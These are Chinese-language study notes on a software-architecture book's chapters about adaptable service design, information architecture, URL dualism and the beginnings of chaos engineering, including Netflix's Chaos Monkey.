> [!tip] 解法：把裸 ID 换成完整 URL
> ```json
> {"itemID": "https://example.com/policies/029292934"}
> ```
> - **如果我们只是想把它当作一个不透明的 token 往下游传，这个 URL 仍然可用。从一个视角看，它仍然只是一个 Unicode 字符串。**
> - **如果我们需要解析它以获取更多信息，这个 URL 也仍然可用。但现在我们不必把"唯一权威方"的知识烘焙进服务。我们可以支持多于一个。**
>
> **顺带一提：使用完整 URL 也让集成测试更容易。我们不再需要"测试版"的其他服务 —— 我们可以提供我们自己的测试替身（test harnesses），并用指向它们的 URL 来代替生产权威方。**
>
> **这个例子全都在"服务间通信"的语境里。但把隐式上下文变成显式上下文，在服务内部也有巨大好处。**
> **如果你做过 Ruby on Rails 系统，你可能在"从一个服务里使用多个关系型数据库"时遇到过困难。那是因为 ActiveRecord 使用一个隐式的数据库连接。当只有一个数据库时这很方便，但当你需要多于一个时就成了阻碍。**
>
> **全局状态是隐式上下文最阴险的形式。这包括配置参数。当你需要从"一个"某个协作对象变成"多于一个"时，这些会拖慢你。**

**Create Options（p307）**

> [!question] 一个建筑学类比：悉尼歌剧院 vs 温切斯特"神秘"屋
> **想象你是一位建筑师 —— 造房子的那种。现在你被要求给标志性的悉尼歌剧院加一个新的侧翼。你能在哪里扩建而不毁掉它？那座澳大利亚地标已经完成了。它是完整的 —— 其愿景的完满表达。没有地方可以扩展它。**
>
> **把同样的请求换成加州圣何塞的温切斯特"神秘"屋（Winchester Mystery House）：**
> > **自 1884 年动工以来，这处房产和宅邸被许多人 —— 包括温切斯特本人 —— 声称被那些死于温切斯特步枪之下的鬼魂所闹。在温切斯特日复一日的指导下，它"从地面向上"的建造昼夜不停，据某些说法从未中断，直到她 1922 年 9 月 5 日去世。**
>
> **你能在不破坏其愿景的清晰性的前提下给这栋房子加一个侧翼吗？绝对能。在某种意义上，持续变化就是这栋房子的愿景 —— 至少对它的已故主人而言。温切斯特屋不像歌剧院那样连贯：楼梯通向天花板；窗户看向隔壁的房间。你也许会称之为"架构债（architecture debt）"。但你必须承认：它允许改变。**
>
> **这两者之所以不同，机械性的原因不亚于艺术性的原因：温切斯特屋上一面平的外墙具有"开一扇门"的潜力；悉尼歌剧院那些光滑曲面的壳则没有。一面平墙创造了一个选项（option）。未来的主人可以行使那个选项，加一个房间、一条走廊，或者一段通向虚无的楼梯。**

> [!abstract] 模块化系统的六个"算子"（modular operators）
> **模块化系统天生比单体系统拥有更多选项。想想用零件组装一台 PC：显卡是一个你可以替换的模块。它给了你一个"施加一次修改"的选项。**
> **在 *Design Rules* [BC00] 里，Carliss Y. Baldwin 和 Kim B. Clark 识别出六个"模块化算子"。他们的工作是在计算机硬件的语境里，但它同样适用于基于分布式服务的系统。每一个模块边界都给了你一个在未来应用这些算子的选项。**

**① Splitting（拆分，p308）**

> [!info] 建议复习原书图表：第 308 页 - Splitting
> **Before**：System 下有 Module 1 / 2 / 3 / 4。**After**：Module 1 变成一个 Shell（Delegates Work），下面挂着 1-a / 1-b / 1-c，Module 2/3/4 不变。
> 核心结论：**拆分的关键是"原模块的接口不变" —— 拆分前它自己处理整件事；拆分后它把工作委派给新模块，但支持同样的接口。**
>
> **拆分把一个设计分解为模块，或把一个模块分解为子模块。这通常是为了分发工作。拆分需要洞察"这些功能如何能被分解"，使新模块间的交叉依赖最小化，并使拆分的额外工作被"更通用模块的增加值"所抵消。**
>
> **例子（两种拆法的对比）：**
>
> | 拆法 | 结构 | 特点 |
> |---|---|
> | **按职能拆** | **Shipping Facade → Shipments / Shipping Cost / Delivery Estimates**，父模块**顺序**调用子模块，把一个的结果传给下一个 | 有顺序依赖 |
> | **按承运商拆** | **Shipping Facade → Carrier 1 / Carrier 2 / Carrier 3**，父模块可以**并行**调用它们，然后决定只呈现最好的结果还是全部结果 | **这些模块表现得更像竞争者；它打破了职能划分里的顺序依赖；而它真正闪光的地方是故障隔离 —— 在按职能的划分里，只要其中一个模块坏了，整个功能就不工作；而按承运商划分时，一个承运商的服务可能宕机或故障，其他的会继续工作。整体上我们仍然能通过其他承运商发货。** |
>
> **当然，这假设父模块是并行发起调用，并且当某个模块无响应时能正确超时。**（呼应 **超时** 与 **断路器**）
>
> **关于拆分的一篇伟大论文是 David Parnas 1971 年的论文 "On the Criteria to Be Used in Decomposing Systems"。**

**② Substituting（替换，p310）**

> [!note] **给定一个模块化设计，"替换"就是把一个模块换成另一个 —— 把一块 NVidia 显卡换成 AMD 的，或反之。**
> **原模块与替代品需要共享一个共同的接口。这并不是说它们有完全相同的接口，只是"父系统所需要的那部分接口"必须相同。微妙的 bug 常常随着替换悄悄溜进来。**
> **在我们的运行示例里，我们可能会用一个来自 UPS 或 FedEx 的物流模块，来替换我们原来自己造的计算器。**

**③ Augmenting and Excluding（增补与排除，p310）**

> [!tip] **增补是往系统里加一个模块；排除是移除一个。这两者都是如此常见的事件，以至于我们可能甚至不把它们当作"改变设计的操作"。**
> **然而，如果你把父系统设计成"把增补和排除当作一等优先事项"，你就会得到一个不同的设计。**
>
> **对比两种分解：**
> | 分解方式 | 能排除几个模块？ |
> |---|---|
> | **按技术线分解**：一个写数据库的模块、一个渲染 HTML 的模块、一个支持 API 的模块、一个把它们粘在一起的模块 | **其中有多少个你能排除？可能排除 API 或 HTML，但大概不能两个都排除。存储接口也许是个"替换"的候选，但不是"排除"的候选！** |
> | **按业务能力分解**：一个推荐相关商品的模块（自带 API、自己管数据）、一个显示客户评分的模块、一个返回当前价格的模块、一个返回厂商建议价的模块 | **现在每一个都可以被单独排除，而不会造成重大破坏。** |
>
> **第二种分解提供更多选项 —— 你有更多可以做排除或增补的地方。**

**④ Inversion（上提/反转，p311）**

> [!info] 建议复习原书图表：第 311–312 页 - Inversion
> **Before**：App API 下挂着 Register、Featured Content、Project、Search Proposal，每一个都自带一个 A/B test。**After**：一个顶层的 **Experimentation** 服务被抬到系统最高层，各个服务不再需要自己决定"把用户放进对照组还是实验组"，只需要读取附加在请求上的一个 header。
> 核心结论：**Inversion 是"把分散在若干模块里的功能提升到系统中更高的层级" —— 它把一个针对通用问题的好解法抽取出来，使其成为一个一等关注点。**
>
> **Inversion 可以是强大的。它创造了一个新的变异维度，并且可以揭示一个商业机会 —— 就像"操作系统"那整个市场。**

**⑤ Porting（移植，p312）**

> [!info] 建议复习原书图表：第 312 页 - Porting
> **System 1（Module 1/2/3）里有一个 Module X 被"ported"到 System 2（Module Y）。**
> 核心结论：**Porting 是"把一个来自不同系统的模块改用于本系统"。任何时候我们使用一个由不同项目或系统创建的服务，我们就是在把这个服务"移植"到我们的系统里。**
>
> **不过 Porting 有增加耦合的风险。它显然意味着一个新的依赖；而如果那个服务的路线图与我们的需求分叉，那我们就必须做一次替换。不过在此期间，我们仍然可能从使用它中获益。**
>
> **这有点类似于把 C 源码从一个操作系统移植到另一个：调用序列可能看起来一样，但有会导致错误的细微差别。新的消费方必须小心地通过"生产中将使用的同一个接口"来充分操练这个模块。**
> **这并不意味着新的调用方必须复制该模块自己跑的所有单元和集成测试 —— 更多是说：调用方应该确保它自己的调用按预期工作。**
>
> **另一种把模块"移植"进我们系统的方式是通过实例化（instantiation）。我们不怎么谈论这个选项，但没有什么规定一个服务的代码只能运行在一个集群里。如果我们需要 fork 那份代码并部署一个新实例，那也是把这个服务引入我们系统的一种方式。**

> [!tip] 六个算子的价值
> **Baldwin 和 Clark 论证说：这六个算子可以创造出任意复杂的模块结构。他们还表明：系统的经济价值随"你可以应用这些算子的选项（或边界）数量"而增加。**
>
> **把这些算子当作思考工具放在口袋里：当你看到一组功能时，想出三种不同的方式把它们拆成模块；想想你如何做出允许排除或增补的模块；看看某个 inversion 是否潜伏在某处。**

> [!tip] Summary（p313）
> **我们看了几种构建架构以使其可适应的方法：**
> - **松散集群是一个很好的起点。**
> - **使用一种进化式架构 —— 微服务、消息、微内核，或者某种不以 m 开头的东西。**
> - **异步在这里有帮助，就像它有助于对抗那些稳定性反模式一样。**
> - **对上下文保持显式，这样服务就能与许多参与者协作，而不是隐含地只连接到一个。**
> - **为未来创造选项。留出空间来应用那些模块化算子。**
>
> **还有最后一个不灵活的来源需要我们处理：那就是我们结构化、传递和引用数据的方式。**

#### 16.4 Information Architecture（p313）

> [!abstract] 什么是信息架构
> **信息架构是我们如何结构化数据。它是我们用来描述"对我们的系统重要之物"的数据和元数据。**
> **我们还需要记住：它不是现实，甚至不是现实的一幅图像。它是一组捕捉了现实某些面向的相关模型。我们的工作是选择要建模哪些面向、略去什么、以及要多具体。**
>
> **当你嵌入在一个范式里时，很难看到它的局限。我们许多人是在关系型数据库和面向对象编程的时代起步的，所以我们倾向于用"相关对象及其状态"来看世界。**
>
> **关系型数据库擅长回答："实体 E 上属性 A 现在的值是什么？"但它们在跟踪"实体 E 上属性 A 的历史"方面就稍逊一筹。它们对图或层次结构相当笨拙，而对图像、声音或视频则糟糕透顶。**
> **别的数据库模型擅长别的问题。**

> [!note] 两个对比性的例子
> 1. **"谁写了《哈姆雷特》？"** —— **在关系模型里，这个问题有一个答案：Shakespeare, William。你的 schema 也许允许共同作者，但它肯定不允许"Kit Marlowe 写了莎士比亚的戏剧"这个理论。那是因为关系型数据库里的表是用来表示事实（facts）的。**
>    **另一方面，一个 RDF 三元组存储里的语句是断言（assertions）而不是事实。那里的每一条语句都带有一个隐含的"哦是吗，谁说的？"挂在上面。**
> 2. **另一个视角：在大多数数据库里，"改变数据库"这个动作是一个瞬时操作，它没有自己的长期现实。但在少数数据库里，事件本身才是首要的。事件被保存为一份日志或流水（journal or log）。"当前状态"这个概念其实是在说："有史以来发生过的一切，其累积效果是什么？"**
>
> **每一种都嵌入了一种建模世界的方式。每一个范式定义了你能表达什么、不能表达什么。它们中没有一个是完整的现实，但它们每一个都能表示关于现实的某些知识。**
>
> **你构建系统的工作是：决定现实的哪些面向对你的系统重要、你打算如何表示它们、以及那种表示如何能随时间存活。你还必须决定哪些概念保持局部于一个应用或服务，哪些概念可以在它们之间共享。共享概念增强了表达能力，但它也创造了会阻碍变更的耦合。**

**Messages, Events, and Commands（p314）**

> [!info] Martin Fowler 对 "event" 一词的四种用法区分
> 在 *"What Do You Mean by 'Event-Driven'?"* 里，**Martin Fowler 指出了 "event" 一词不幸的重载（overloading）。他和他的同事识别出事件被使用的三种主要方式，外加一个常与事件混淆的第四个术语：**
>
> | 术语 | 含义 |
> |---|---|
> | **Event notification** | **一次发后不理（fire-and-forget）、单向的公告。不期望也不使用任何响应。** |
> | **Event-carried state transfer** | **一种复制实体或实体的一部分的事件，以便其他系统能完成它们的工作。** |
> | **Event sourcing** | **所有变更都被记录为描述该变更的事件。** |
> | **Command-query responsibility segregation（**CQRS**）** | **用不同的结构来读和写。它与事件不是同一回事，但事件常常出现在"命令"那一侧。** |
>
> **Event sourcing 因为 Apache Kafka 而获得了支持 —— Kafka 是一个持久化事件总线。它把消息队列的特性与分布式日志的特性融合在一起。事件永远留在日志里，或者至少直到你把空间用光。**
> **有了 event sourcing，事件本身成为权威记录。但由于遍历历史上的每一个事件来算出"实体 E 上属性 A 的值"可能很慢，我们常常保留视图（views）来让回答那个问题变得快。**

> [!info] 建议复习原书图表：第 315 页 - 事件日志与多个视图
> **事件日志从 t=0 一路向后，View A / View B / View C 各自从不同的 read index 投影；还有一个 Snapshot。**
> 核心结论：**有了一份事件日志，若干视图可以各自以不同方式投影事物。它们中没有一个比其他的更"真"。事件日志才是唯一的真相；其他的都是缓存，被优化来回答某一类特定问题。这些视图甚至可以把它们的当前状态存在自己的数据库里（如图中的 "snapshot"）。**

> [!warning] 事件版本化的三条实操建议
> **版本化在事件上可能是一个真正的挑战，尤其一旦你有了"以年计"的事件存量。**
> 1. **远离封闭格式，比如序列化对象。**
> 2. **倾向于开放格式，比如 JSON 或自描述消息。**
> 3. **避免那些需要"基于 schema 做代码生成"的框架；同样避免任何要求你"为每一种消息类型写一个类"或使用基于注解的映射的东西。**
>
> **把消息当作数据而不是对象来对待，你在支持非常旧的格式时会好过得多。**
>
> **你还需要应用第 14 章 Handling Versions（p263）讨论过的一些版本化原则。在某种意义上：一个消息发送方正在与一个未来的（可能尚未写出的）接口通信；一个消息读取方正在接收一个来自遥远过去的调用。所以数据版本化绝对是一个关注点。**
>
> **使用消息肯定会带来复杂度。人们倾向于以一种内在同步的方式表达业务需求。要把它们转换成异步的，需要一些创造性的思考。**

**Services Control Their Identifiers（p316）**

> [!question] 假设你在一家在线零售商工作，需要构建一个 "catalog"（商品目录）服务。你会在 Embrace Plurality（p321）看到：一个目录永远不够。一个目录服务真的应该处理很多个目录。那么，我们应该如何标识"哪个目录属于哪个用户"？
>
> **第一种、最显然的做法是给每个目录分配一个 owner**，并在请求里带上 owner ID。

> [!info] 建议复习原书图表：第 316 页 - 带 owner ID 的 catalog 协议（错误做法）
> **Caller → Catalogs Service：Add（POST Owner ID 和 Item data）→ Item URL；Query（GET on search URL with owner ID 和 query params）→ Results。**
>
> **这有两个问题：**
> 1. **catalog 服务必须耦合到一个特定的"用户权威方"。这意味着调用方与提供方必须参与同一个认证与授权协议。那个协议当然会在你组织的边界处停止 —— 所以这自动使与合作伙伴协作变得困难。但它也提高了使用这个新服务的门槛。**
> 2. **一个 owner 只能拥有一个目录。如果一个消费方应用需要多于一个目录，它必须在那个权威服务里创建多个身份**（**例如在 Active Directory 里创建多个账户 ID**）。

> [!tip] 正确做法：让服务自己颁发标识符
> **我们应该把"所有权"这个概念从 catalog 服务里彻底移除。它应该乐于为任何想要的人创建许许多多细粒度的目录。这意味着协议看起来更像下一张图：任何用户都可以创建一个目录；catalog 服务为那个特定目录颁发一个标识符；用户在后续请求里提供那个 catalog ID。当然，一个 catalog URL 就是一个完全够用的标识符。**

> [!info] 建议复习原书图表：第 317 页 - 由服务颁发标识符的 catalog 协议
> **Caller → Catalogs Service：Create（POST to Catalogs Service）→ Catalog URL；Add（PUT to Catalog URL）→ Item URL；Query（GET on Catalog URL with query params）→ Results。**
> 核心结论：**实际上，catalog 服务就像一个小小的独立 SaaS 生意。它有很多客户，而客户们自己决定想怎么用那个目录。有些用户会很忙、很动态 —— 他们会一直改他们的目录。另一些用户可能时间有限，也许只是为一个一次性促销建一个目录。这完全没问题。不同的用户甚至可以有不同的所有权模型。**

> [!note] 授权怎么办？用 Policy Proxy
> **你可能仍然需要确保调用方被允许访问某个特定目录 —— 当你把这个服务开放给你的业务伙伴时尤其如此。**
>
> **如图（第 318 页）所示，一个"策略代理（policy proxy）"可以把一个 client ID（无论那个 client 是内部的还是外部的，没有区别）映射到一个 catalog ID。这样，所有权和访问控制的问题就可以被从 catalog 服务本身里分解出来，放进一个更集中受控的位置。**
>
> > **服务应该颁发它们自己的标识符。让调用方去跟踪所有权。这让服务在多得多的语境中有用。**

**URL Dualism（p318）**

> [!note] 一个类比：词与"词"
> **我们可以用引号来谈论一个词，而不是使用那个词本身。例如我们可以说："verbose" 这个词的意思是"用了太多词"。这有点像指针与值之间的区别。我们理解：指针作为引用那个值的一种方式而存在。**

> [!abstract] URL 的二重性
> **URL 具有同样的二重性。一个 URL 是对某个值的表示的引用（reference）。你可以通过解析它把这个 URL 换成那个表示 —— 就像解引用那个指针。像一个指针一样，你也可以把这个 URL 当作一个标识符四处传递。**
> **一个程序可能收到一个 URL，把它当作文本字符串存起来，并传递下去，而从不尝试解析它。或者你的程序可能把这个 URL 存为某个事物或某个人的标识符，以便稍后当调用方出示同一个 URL 时返回它。**
>
> **如果我们真的利用这种二重性，我们就能打破许多看起来不可能打破的依赖。**

> [!warning] 零售业的例子：从"一个数据库"到"两个数据库"再到"多个数据库"
> **一个零售商有一个漂亮的站点来展示商品。获取商品信息的典型方式如第 319 页上图：一个入向请求包含一个 item ID；前端在数据库里查那个 ID，拿到商品详情，然后展示它们。**
> **显然这能工作。大量生意就是用这个模型做成的！**
>
> **但考虑一下：当我们的零售商收购了另一个品牌时会发生什么？现在我们必须把那家零售商的所有商品弄进我们的数据库。那通常非常困难，于是我们决定让前端去看 item ID 并决定打哪个数据库**（第 319 页下图：**"items like ab\* come from new hotness"**）。
>
> **问题是：我们现在恰好有两个商品数据库。而在计算机系统里，"二" 是一个荒谬的数字。唯一说得通的数字是"零"、"一"和"多"。**

> [!info] 建议复习原书图表：第 320 页 - 用 URL 二重性支持"多"个数据库
> **itemID = `http://example.com/new/hot/9876`**；前端的 Catalog 拿到 URL 后，经由 **Proxy with Rewrites** → **New Hotness Items Service** → （左侧）**Old & Busted Items**，也可经由 **Outbound API Gateway** → **External Partner**。
> 核心结论：**用 URL 同时充当"商品标识符"和"可解析的资源"，我们就支持了"多" —— 前端现在可以使用那些"在它被创建时甚至还不存在"的服务。只要新服务返回那个商品的一个有用表示，它就能工作。**
>
> **在每一次调用上都把每个 URL 解析到源系统，看起来可能很贵。没关系 —— 引入一个 HTTP 缓存来降低延迟。**
>
> **这个做法最美妙的部分是：前端现在可以使用那些在它被创建时甚至还不存在的服务。只要那个新服务返回那个商品的一个有用的表示，它就能工作。**
>
> **而且谁说商品详情必须由动态的、数据库支撑的服务提供？如果你只按 URL 查这些东西，尽管把静态的 JSON、HTML 或 XML 文档发布到一个文件服务器上就好。就此而言，没有什么规定这些商品表示必须来自你自己公司内部 —— 那个 item URL 可以指向一个出向 API 网关，由它把请求代理给一个供应商或合作伙伴。**
>
> **你也许会认出这是 "Explicit Context"（p306）的一个变体。我们用 URL，因为它们随身携带了"取回底层表示"所需的上下文。它比"把商品 ID 数字插进一个服务调用的 URL 模板字符串"给了我们多得多的灵活性。**

> [!warning] 一个安全警告
> **这里你确实需要小心一点：不要对"外部用户传进来的任意 URL"发起请求。**
> **参见第 11 章 **安全**（p215），那里有一大堆攻击者可以利用这一点对付你的、令人震惊的方式。**
> **在实践中，你需要对你发出给用户的 URL 做加密。这样你就能验证你收到的任何东西确实是你自己生成的。**

**Embrace Plurality（p321）**

> [!abstract] "单一记录系统"的问题
> **企业架构的一个基本模式是"单一记录系统（Single System of Record）"。其思想是：任何特定概念都应该恰好起源于一个系统，而那个系统将成为该概念下实体的全企业权威。**
> **难的部分是让企业的所有部分就"那些概念到底是什么"达成一致。**
>
> **挑一个你领域里重要的名词，你会发现一个"应该管理该名词的每一个实例"的系统：customer、order、account、payment、policy、patient、location 等等。一个名词看起来简单 —— 它骗了我们。**
> **在你的组织里，你会为每个名词收集到好几种定义。例如：**
> - **客户是一家与我们存在合同关系的公司。**
> - **客户是有权拨打我们支持热线的人。**
> - **客户是一个欠我们钱、或过去付过我们钱的人。**
> - **客户是我在一次贸易展上见过一次、也许将来某天会买点东西的人。**
>
> **所以到底是哪一个？真相是：客户是所有这些东西。**

> [!note] 一点文学理论：名词会崩解
> **忍受我再讲一分钟文学理论：名词会崩解。"成为一个客户"并不是一个人或一家公司的定义性特征。没有人早上醒来会说"我很高兴能成为 General Mills 的客户！"**
> **"客户"描述的是那个实体的一个面向（facet）。它是关于你的组织如何与那个实体相关联。**
> - **对你的销售团队来说，客户是一个也许某天会签另一份合同的人。**
> - **对你的支持组织来说，客户是一个被允许提工单的人。**
> - **对你的会计部门来说，客户由一段商业关系来定义。**
>
> **这些群体中的每一个对"客户"的不同属性感兴趣。每一个都对"客户是什么"这个想法施加不同的生命周期。你的支持团队不希望它的"按姓名搜索"结果里塞满你的销售团队曾经追过的每一个潜在客户。甚至"谁被允许创建一个客户实例？"这个问题也会各不相同。**
>
> **这个挑战曾经是全企业共享对象库的祸根，现在则是全企业共享服务的祸根。**

> [!warning] 还有"暗物质"问题
> **好像那些问题还不够似的，还有一个"暗物质（dark matter）"问题：一个记录系统必须为它的实体挑一个模型。任何不符合该模型的东西都无法在那里被表示。**
> **要么它会进入另一个（可能是隐蔽的）数据库，要么它就根本不被表示在任何地方。**

> [!tip] 解法：联邦式的权威区（federated zones of authority）
> **我们不应该为任何给定概念创建一个单一记录系统，而应该以"联邦式的权威区"来思考。我们允许不同的系统拥有它们自己的数据，但我们强调通过共同格式和表示来进行互换。**
>
> **把这想成企业级的"鸭子类型（duck-typing）"：如果你能用一个 URL 换回一个"你可以当作客户来用"的表示，那么就你而言，它就是一个客户服务 —— 无论那份数据是来自一个数据库还是一个静态文件。**

**Avoid Concept Leakage（p322）**

> [!info] 真实案例：电子产品零售商卖数字音乐 —— "price point" 概念泄漏
> **一家电子产品零售商在数字音乐这件事上入场很晚。但它想开始在自己的网站上销售单曲。这个项目给它的数据模型提出了许多挑战。其中一颗硬坚果是关于定价的。**
> **公司现有的系统被设置为"对每个商品单独定价"。但对于数字音乐，公司想要有能力以非常大的组来定价和重新定价 —— 数十万首曲目可能一夜之间从 $0.99 变成 $0.89。它的产品管理和商品陈列工具没有一个能处理这件事。**
>
> **有人为产品管理数据库创造了 "price point"（价格点）作为一个实体的概念。这样，每一条曲目记录都可以有一个字段指向它特定的价格点。然后商家只需要改那个 price point 上的 "amount" 字段，所有相关曲目就会被重新定价。**
> **这是一个优雅的解决方案，直接匹配了用户对这些新数字曲目定价的概念模型。**
>
> **棘手的问题出现在我们开始谈论"所有其他需要接收 price points 数据馈送的下游系统"时。**
> - **在此之前，商品有价格。类目、产品、商品这些基本的客户可见概念已经非常稳固。部门、大类、小类这条内部层级也被充分理解。基本上每一个接收商品数据的系统也接收这些其他概念。**
> - **但它们全都也需要接收 price point 数据吗？**
>
> **把这个 price point 作为一个全局概念引入零售商整个系统星座，是一次巨大的变更。涟漪效应会在数年内被感受到。协调引入那个概念所需的所有发布，会让 Rube Goldberg 都摇头叹息。但看起来那就是必需的 —— 因为其他每一个系统当然都需要知道对那些曲目该显示、收取或记账什么价格。**

> [!warning] 诊断：这是一个"概念泄漏"
> **但 price point 并不是其他系统为自己的目的所需要的概念。它们只是需要它，因为上游数据模型的一次变更让商品数据变得不完整了。**
>
> **那是一个泄漏到整个企业的概念。price point 是上游系统为了获得杠杆（leverage）而需要的一个概念 —— 它是让人类在那个产品主数据库里处理复杂度的一种方式。对每一个下游系统来说，它是偶然复杂度（incidental complexity）。**
> **如果上游系统在发布商品时把价格属性摊平（flattened out）到商品上，这家零售商会得到同样好的服务。**

> [!note] 结论
> **不存在"自然的数据模型"这种东西，只有我们做出的关于"如何表示事物、关系以及随时间的变化"的选择。**
> **我们需要小心地把内部概念暴露给其他系统。那会创造阻碍未来变更的语义耦合和运维耦合。**

> [!tip] Summary（p323）
> **我们不捕捉现实，我们只建模它的某些方面。不存在"自然的"数据模型，只有我们做出的选择。每一种数据建模范式都让某些陈述容易、另一些困难、另一些不可能。重要的是就"何时使用关系型、文档、图、键值或时序数据库"做出刻意的选择。**
>
> **我们总是需要思考：应该记录新状态，还是记录导致新状态的那次变更。传统上我们构建系统来持有当前状态，因为那时候世界上就是没有足够的磁盘空间。那已经不是我们今天的问题了！**
>
> **标识符的使用与滥用造成系统之间大量不必要的耦合。我们可以通过"让我们的服务颁发标识符、而不是接收一个 owner ID"来反转这种关系。我们也可以利用 URL 的二重性，让它既充当一个不透明的 token，又充当一个我们可以解引用以获得实体的地址。**
>
> **最后，我们必须小心把概念暴露给其他系统。我们可能在强迫它们去处理比它们需要的更多的结构和逻辑。**

#### 16.5 Wrapping Up（p324）

> [!abstract] 全章（也是全书思想层面）的收尾
> **变化是软件的定义性特征。那种变化 —— 那种适应 —— 始于发布。发布是软件真正生命的开始；在那次发布之前的一切都是妊娠期（gestation）。**
> **系统要么随时间成长、适应它们不断变化的环境，要么衰败，直到它们的成本超过它们的收益，然后死去。**
>
> **我们可以通过"把发往生产的发布规划为软件的一个组成部分"来让变更成本更低、伤害更小。这与"为软件内部的变更做设计、却无视让那个变更在生产中生效的那个动作"形成对照。**

---

### 第 17 章 Chaos Engineering（p325）

> [!abstract] 开篇对话
> **想象一段这样开头的对话：**
> > **"嘿老板，我打算登录生产环境去杀掉一些机器。这儿那儿杀几台。应该不会伤到什么。"你说。**
>
> **你觉得这段对话的其余部分会怎么发展？它可能以人力资源部的一次来访和一份"清理你的办公桌"的命令告终。甚至可能是去当地精神病院的一次访问！**
> **杀掉实例原来是一个激进的想法 —— 但不是一个疯狂的想法。它是一种新兴学科中的一种技术，这个学科叫"混沌工程（Chaos Engineering）"。**

#### 17.1 Breaking Things to Make Them Better（p325）

> [!abstract] 定义（来自 principlesofchaos.org）
> **混沌工程是"在一门分布式系统上进行实验，以建立对该系统承受生产中湍流条件能力的信心"的学科。**
> **这意味着它是经验性的（empirical）而不是形式化的。我们不用模型来理解系统"应该"做什么。我们跑实验来学习它"实际"做什么。**

> [!warning] 为什么必须在生产、必须看整个系统
> 1. **混沌工程处理的是分布式系统，常常是大规模系统。Staging 或 QA 环境对"生产中的大规模行为"没多少指导意义。**
>    - **在 Scaling Effects（p71）我们看到：不同比例的实例会如何在生产中造成性质上不同的行为。这同样适用于流量：拥塞的网络与不拥塞的网络在性质上表现不同。在一个低延迟、低丢包的网络里工作良好的系统，在一个拥塞的网络里可能坏得很惨。**
>    - **我们还必须考虑 staging 环境的经济学：它们永远不会是生产的全尺寸复制品。你会为了做 Facebook 的 staging 版本而去建第二个 Facebook 吗？当然不会。这一切都使得很难从一个非生产环境获得对整个系统的理解。**
> 2. **为什么要强调"整个系统"？许多问题只在整个系统里才显露出来**（**例如：过多的重试导致超时、**级联故障**、**Dogpile**、慢响应、以及单点故障，仅举几例**）。
> 3. **由于规模问题，我们无法在非生产环境里模拟这些；我们也无法通过"在隔离中测试组件"来获得信心。**
>
> **事实证明：就像并发一样，安全（safety）不是一个可组合的性质（not a composable property）。两个服务各自可能是安全的，但它们的组合并不必然是安全的。**

> [!info] 建议复习原书图表：第 326 页 - 两个提供方各自安全，串联起来却不安全
> **Client 对它的调用强制 50 毫秒 **超时**。Provider 1 与 Provider 2 各自的响应时间分布相同：平均 20 毫秒，观测到的 99.9 百分位是 30 毫秒（图中分布画到 40ms）。**
> 核心结论：**客户端单独调用其中任何一个服务都有很高的信心。但假设它需要按顺序调用两者 —— 平均而言两次调用仍然满足 50 毫秒的预算；然而有相当大百分比的调用会打破那个窗口。客户端现在看起来不可靠了。** 这就是为什么混沌工程强调整个系统的视角 —— **它处理的是在单个组件中无法观察到的涌现性质（emergent properties）。**

#### 17.2 Antecedents of Chaos Engineering（p326）

> [!note] 学科来源
> **混沌工程汲取自许多与安全性、可靠性和控制相关的其他领域，例如控制论（cybernetics）、复杂适应系统、以及对高可靠性组织（high-reliability organizations）的研究。特别是"韧性工程（resilience engineering）"这个多学科领域，为混沌的新方向提供了一个丰富的探索领域。**

> [!info] 建议复习原书图表：第 327 页 - Dekker 的"漂向失败"三边界
> 一个系统存在于一个具有三条关键边界的领域中：**Limit of Safety（安全边界）、Limit of Economy（经济边界）、Limit of Capacity（容量边界）**；系统随时间 **Drift over time（漂移）**，逼近 **Safety Barrier（安全屏障）**。
>
> **在 *Drift into Failure* [Sid11] 里，韧性工程的先驱之一 Sidney Dekker 谈到了"漂移（drift）"这一现象。**
> **（在这个语境下，当 Dekker 谈"系统"时，他指的是人、技术和流程的整个集合，而不仅仅是信息系统。）**
>
> - **随时间推移，存在提升系统经济回报的压力。人性也意味着人们不想在"可能生产力的上限"上工作。这些力量合起来创造了一个梯度，把整个系统推向安全边界、以及我们为防止灾难而建起的那些屏障。**

> [!info] 航空公司的类比：经济最优高度 = 容错空间最小
> **Dekker 用一架客机作为例子来阐释这个想法。喷气式飞机在更高海拔能飞得更快**（**但要受到燃油效率的取舍**）。**更快的航程意味着飞机更多的周转，从而通过运送更多乘客获得更大收入。然而，在"收入最优"的飞行高度上，飞机的失速速度（stall speed）与"飞行操纵面造成湍流的速度"之间的区间，要比在空气更稠密处窄得多。因此，在经济最优的高度上，犯错的余地更小。**
>
> **我们可以在一个分布式系统里看到同样的效应**（这里用的是我们通常意义上的"系统"）：**在没有其他力量的情况下，我们会为最大收益而优化系统。我们会把吞吐推到机器和网络所能承受的极限。系统会被最大化利用、最大化盈利……直到一次中断发生的那一刻。**
>
> > **高度高效的系统处理中断的能力很差。它们倾向于一次性全部崩掉。**
>
> **混沌工程提供了那个平衡力。它源自这样一个观点：我们需要在一个充满敌意、湍流的世界里为"可用性和对中断的容忍度"来优化我们的系统，而不是在一个理想化的环境里瞄准吞吐。**

> [!abstract] 三条通向混沌工程的思想线索
>
> **① "基本调节器悖论"（fundamental regulator paradox）** —— 在 *General Principles of Systems Design* [Wei88] 里，Gerald Weinberg 描述了它（**这里 regulator 是"反馈与控制组件"意义上的，不是政府意义上的**）：
> > **"调节器的任务是消除变异，但这种变异是关于其工作质量的终极信息来源。因此，一个调节器做得越好，它得到的关于如何改进的信息就越少。"**
>
> **这句话曾被转述为："在你的 IT 人员去度假之前，你不会知道你有多依赖他们。"**

> **② "大众面包车"悖论（Volkswagen microbus paradox）**
> **你学会修理那些经常坏的东西。你不会学会修理那些很少坏的东西。但那意味着：当它们真的坏的时候，情况很可能会更加凶险。**
> **我们想要一个持续的、低水平的损坏量，以确保我们的系统能扛得住那些大事。**

> **③ Nassim Taleb 的 *Antifragile* [Tal12]**
> **它描述了那些"从压力中变强"的系统。分布式信息系统天然不属于那一类！**
> **事实上，我们预期失序（disorder）会发生，但我们希望确保在正常运行期间有足够多的失序，这样当它真的发生时我们的系统不会手足无措。**
> **我们使用混沌工程，就像一个举重运动员使用铁块：创造可容忍水平的压力与破坏，以随时间增加系统的力量。**

#### 17.3 The Simian Army（p328）

> [!info] Netflix 的 Chaos Monkey
> **混沌工程最著名的例子大概就是 Netflix 的 "Chaos Monkey"。每隔一阵，这只猴子醒来，挑一个自动伸缩集群，然后杀掉其中一个实例。那个集群应该自动恢复。如果它没有，那就有问题了，拥有那个服务的团队必须修好它。**
>
